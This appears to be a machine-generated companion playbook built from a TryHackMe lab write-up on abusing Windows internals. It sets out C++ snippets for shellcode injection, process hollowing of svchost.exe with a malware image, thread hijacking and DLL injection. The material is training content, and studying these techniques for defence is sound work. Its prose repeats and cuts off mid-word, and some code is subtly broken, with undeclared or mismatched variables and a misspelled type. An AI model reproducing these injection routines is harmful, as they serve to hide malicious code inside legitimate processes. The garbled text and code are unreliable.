# Abusing Windows Internals

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7090D28E2005028D`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Abusing Windows Internals.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Abusing%20Windows%20Internals.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Unknown
**Difficulty:** 

## Description

Windows internals are core to how the Windows operating system functions; this provides adversaries with a lucrative target for nefarious use. Windows internals can be used to hide and execute code, evade detections, and chain with other techniques or exploits. The term Windows internals can encapsulate any component found on the back-end of the Windows operating system. This can include processes, file formats, COM (Component Object Model), task scheduling, I/O System, etc. This room will focus on abusing and exploiting processes and their components, DLLs (Dynamic Link Libraries), and the PE (Portable Executable) format. Learning Objectives Understand how internal components are vulnerable

## Concept

Windows internals are core to how the Windows operating system functions; this provides adversaries with a lucrative target for nefarious use. Windows internals can be used to hide and execute code, evade detections, and chain with other techniques or exploits. The term Windows internals can encapsulate any component found on the back-end of the Windows operating system. This can include processes, file formats, COM (Component Object Model), task scheduling, I/O System, etc. This room will focus on abusing and exploiting processes and their components, DLLs (Dynamic Link Libraries), and the PE (Portable Executable) format. Learning Objectives Understand how internal components are vulnerable

## Objective

Reproduce the documented solution for Abusing Windows Internals and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Abusing Processes
- Abusing Processes (command 2)
- Abusing Processes (command 3)
- Expanding Process Abuse

## Tools

strings, file

## Phases

### analysis: Abusing Processes

Applications running on your operating system can contain one or more processes. Processes maintain and represent a program that’s being executed. Processes have a lot of other sub-components and directly interact with memory or virtual memory, making them a perfect candidate to target. The table below describes each critical component of processes and their purpose. Process Component Purpose Private Virtual Address Space Virtual memory addresses the process is allocated. Executable Program Defi

Documented artifact:
processHandle = OpenProcess(
	PROCESS_ALL_ACCESS, // Defines access rights
	FALSE, // Target handle will not be inhereted
	DWORD(atoi(argv[1])) // Local process supplied by command-line arguments 
);

### analysis: Abusing Processes (command 2)

Applications running on your operating system can contain one or more processes. Processes maintain and represent a program that’s being executed. Processes have a lot of other sub-components and directly interact with memory or virtual memory, making them a perfect candidate to target. The table below describes each critical component of processes and their purpose. Process Component Purpose Private Virtual Address Space Virtual memory addresses the process is allocated. Executable Program Defi

Documented artifact:
remoteBuffer = VirtualAllocEx(
	processHandle, // Opened target process
	NULL, 
	sizeof shellcode, // Region size of memory allocation
	(MEM_RESERVE | MEM_COMMIT), // Reserves and commits pages
	PAGE_EXECUTE_READWRITE // Enables execution and read/write access to the commited pages
);

### analysis: Abusing Processes (command 3)

Applications running on your operating system can contain one or more processes. Processes maintain and represent a program that’s being executed. Processes have a lot of other sub-components and directly interact with memory or virtual memory, making them a perfect candidate to target. The table below describes each critical component of processes and their purpose. Process Component Purpose Private Virtual Address Space Virtual memory addresses the process is allocated. Executable Program Defi

Documented artifact:
WriteProcessMemory(
	processHandle, // Opened target process
	remoteBuffer, // Allocated memory region
	shellcode, // Data to write
	sizeof shellcode, // byte size of data
	NULL
);

### analysis: Expanding Process Abuse

In the previous task, we discussed how we can use shellcode injection to inject malicious code into a legitimate process. In this task we will cover process hollowing. Similar to shellcode injection, this technique offers the ability to inject an entire malicious file into a process. This is accomplished by “hollowing” or un-mapping the process and injecting specific PE (Portable Executable) data and sections into the process. At a high-level process hollowing can be broken up into six steps: Cr

Documented artifact:
LPSTARTUPINFOA target_si = new STARTUPINFOA(); // Defines station, desktop, handles, and appearance of a process
LPPROCESS_INFORMATION target_pi = new PROCESS_INFORMATION(); // Information about the process and primary thread
CONTEXT c; // Context structure pointer

if (CreateProcessA(
	(LPSTR)"C:\\\\Windows\\\\System32\\\\svchost.exe", // Name of module to execute
	NULL,
	NULL,
	NULL,
	TRUE, // Handles are inherited from the calling process
	CREATE_SUSPENDED, // New process is suspended
	NULL,
	NULL,
	target_si, // pointer to startup info
	target_pi) == 0) { // pointer to process information
	cout << "[!] Failed to create Target process. Last Error: " << GetLastError();
	return 1;

### analysis: Expanding Process Abuse (command 2)

In the previous task, we discussed how we can use shellcode injection to inject malicious code into a legitimate process. In this task we will cover process hollowing. Similar to shellcode injection, this technique offers the ability to inject an entire malicious file into a process. This is accomplished by “hollowing” or un-mapping the process and injecting specific PE (Portable Executable) data and sections into the process. At a high-level process hollowing can be broken up into six steps: Cr

Documented artifact:
HANDLE hMaliciousCode = CreateFileA(
	(LPCSTR)"C:\\\\Users\\\\tryhackme\\\\malware.exe", // Name of image to obtain
	GENERIC_READ, // Read-only access
	FILE_SHARE_READ, // Read-only share mode
	NULL,
	OPEN_EXISTING, // Instructed to open a file or device if it exists
	NULL,
	NULL
);

### analysis: Expanding Process Abuse (command 3)

In the previous task, we discussed how we can use shellcode injection to inject malicious code into a legitimate process. In this task we will cover process hollowing. Similar to shellcode injection, this technique offers the ability to inject an entire malicious file into a process. This is accomplished by “hollowing” or un-mapping the process and injecting specific PE (Portable Executable) data and sections into the process. At a high-level process hollowing can be broken up into six steps: Cr

Documented artifact:
DWORD maliciousFileSize = GetFileSize(
	hMaliciousCode, // Handle of malicious image
	0 // Returns no error
);

PVOID pMaliciousImage = VirtualAlloc(
	NULL,
	maliciousFileSize, // File size of malicious image
	0x3000, // Reserves and commits pages (MEM_RESERVE | MEM_COMMIT)
	0x04 // Enables read/write access (PAGE_READWRITE)
);

### analysis: Abusing Process Components

At a high-level thread (execution) hijacking can be broken up into eleven steps: Locate and open a target process to control. Allocate memory region for malicious code. Write malicious code to allocated memory. Identify the thread ID of the target thread to hijack. Open the target thread. Suspend the target thread. Obtain the thread context. Update the instruction pointer to the malicious code. Rewrite the target thread context. Resume the hijacked thread. We will break down a basic thread hijac

Documented artifact:
HANDLE hProcess = OpenProcess(
	PROCESS_ALL_ACCESS, // Requests all possible access rights
	FALSE, // Child processes do not inheret parent process handle
	processId // Stored process ID
);
PVOIF remoteBuffer = VirtualAllocEx(
	hProcess, // Opened target process
	NULL, 
	sizeof shellcode, // Region size of memory allocation
	(MEM_RESERVE | MEM_COMMIT), // Reserves and commits pages
	PAGE_EXECUTE_READWRITE // Enables execution and read/write access to the commited pages
);
WriteProcessMemory(
	processHandle, // Opened target process
	remoteBuffer, // Allocated memory region
	shellcode, // Data to write
	sizeof shellcode, // byte size of data
	NULL
);

**Expected:** SuspendThread(hThread);
...
ResumeThread(
	hThread // Handle for the thread
);

### analysis: Abusing Process Components (command 2)

At a high-level thread (execution) hijacking can be broken up into eleven steps: Locate and open a target process to control. Allocate memory region for malicious code. Write malicious code to allocated memory. Identify the thread ID of the target thread to hijack. Open the target thread. Suspend the target thread. Obtain the thread context. Update the instruction pointer to the malicious code. Rewrite the target thread context. Resume the hijacked thread. We will break down a basic thread hijac

Documented artifact:
THREADENTRY32 threadEntry;

HANDLE hSnapshot = CreateToolhelp32Snapshot( // Snapshot the specificed process
	TH32CS_SNAPTHREAD, // Include all processes residing on the system
	0 // Indicates the current process
);
Thread32First( // Obtains the first thread in the snapshot
	hSnapshot, // Handle of the snapshot
	&threadEntry // Pointer to the THREADENTRY32 structure
);

while (Thread32Next( // Obtains the next thread in the snapshot
	snapshot, // Handle of the snapshot
	&threadEntry // Pointer to the THREADENTRY32 structure
)) {

**Expected:** SuspendThread(hThread);
...
ResumeThread(
	hThread // Handle for the thread
);

### analysis: Abusing Process Components (command 3)

At a high-level thread (execution) hijacking can be broken up into eleven steps: Locate and open a target process to control. Allocate memory region for malicious code. Write malicious code to allocated memory. Identify the thread ID of the target thread to hijack. Open the target thread. Suspend the target thread. Obtain the thread context. Update the instruction pointer to the malicious code. Rewrite the target thread context. Resume the hijacked thread. We will break down a basic thread hijac

Documented artifact:
if (threadEntry.th32OwnerProcessID == processID) // Verifies both parent process ID's match
		{
			HANDLE hThread = OpenThread(
				THREAD_ALL_ACCESS, // Requests all possible access rights
				FALSE, // Child threads do not inheret parent thread handle
				threadEntry.th32ThreadID // Reads the thread ID from the THREADENTRY32 structure pointer
			);
			break;
		}

**Expected:** SuspendThread(hThread);
...
ResumeThread(
	hThread // Handle for the thread
);

### analysis: Abusing DLLs

At a high-level DLL injection can be broken up into six steps: Locate a target process to inject. Open the target process. Allocate memory region for malicious DLL. Write the malicious DLL to allocated memory. Load and execute the malicious DLL. We will break down a basic DLL injector to identify each of the steps and explain in more depth below. At step one of DLL injection, we must locate a target thread. A thread can be located from a process using a trio of Windows API calls: CreateToolhelp3

Documented artifact:
DWORD getProcessId(const char *processName) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot( // Snapshot the specificed process
			TH32CS_SNAPPROCESS, // Include all processes residing on the system
			0 // Indicates the current process
		);
    if (hSnapshot) {
        PROCESSENTRY32 entry; // Adds a pointer to the PROCESSENTRY32 structure
        entry.dwSize = sizeof(PROCESSENTRY32); // Obtains the byte size of the structure
        if (Process32First( // Obtains the first process in the snapshot
					hSnapshot, // Handle of the snapshot
					&entry // Pointer to the PROCESSENTRY32 structure
				)) {
            do {
                if (!strcmp( // Compares two strings to determine if the process name matches
									entry.szExeFile, // Executable file name of the current process from PROCESSENTRY32
									processName // Supplied process name
								)) { 
                    return entry.th32ProcessID; // Process ID of matched process
                }

### analysis: Abusing DLLs (command 2)

At a high-level DLL injection can be broken up into six steps: Locate a target process to inject. Open the target process. Allocate memory region for malicious DLL. Write the malicious DLL to allocated memory. Load and execute the malicious DLL. We will break down a basic DLL injector to identify each of the steps and explain in more depth below. At step one of DLL injection, we must locate a target thread. A thread can be located from a process using a trio of Windows API calls: CreateToolhelp3

Documented artifact:
HANDLE hProcess = OpenProcess(
	PROCESS_ALL_ACCESS, // Requests all possible access rights
	FALSE, // Child processes do not inheret parent process handle
	processId // Stored process ID
);

### analysis: Abusing DLLs (command 3)

At a high-level DLL injection can be broken up into six steps: Locate a target process to inject. Open the target process. Allocate memory region for malicious DLL. Write the malicious DLL to allocated memory. Load and execute the malicious DLL. We will break down a basic DLL injector to identify each of the steps and explain in more depth below. At step one of DLL injection, we must locate a target thread. A thread can be located from a process using a trio of Windows API calls: CreateToolhelp3

Documented artifact:
LPVOID dllAllocatedMemory = VirtualAllocEx(
	hProcess, // Handle for the target process
	NULL, 
	strlen(dllLibFullPath), // Size of the DLL path
	MEM_RESERVE | MEM_COMMIT, // Reserves and commits pages
	PAGE_EXECUTE_READWRITE // Enables execution and read/write access to the commited pages
);

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Abusing Windows Internals.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Abusing%20Windows%20Internals.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
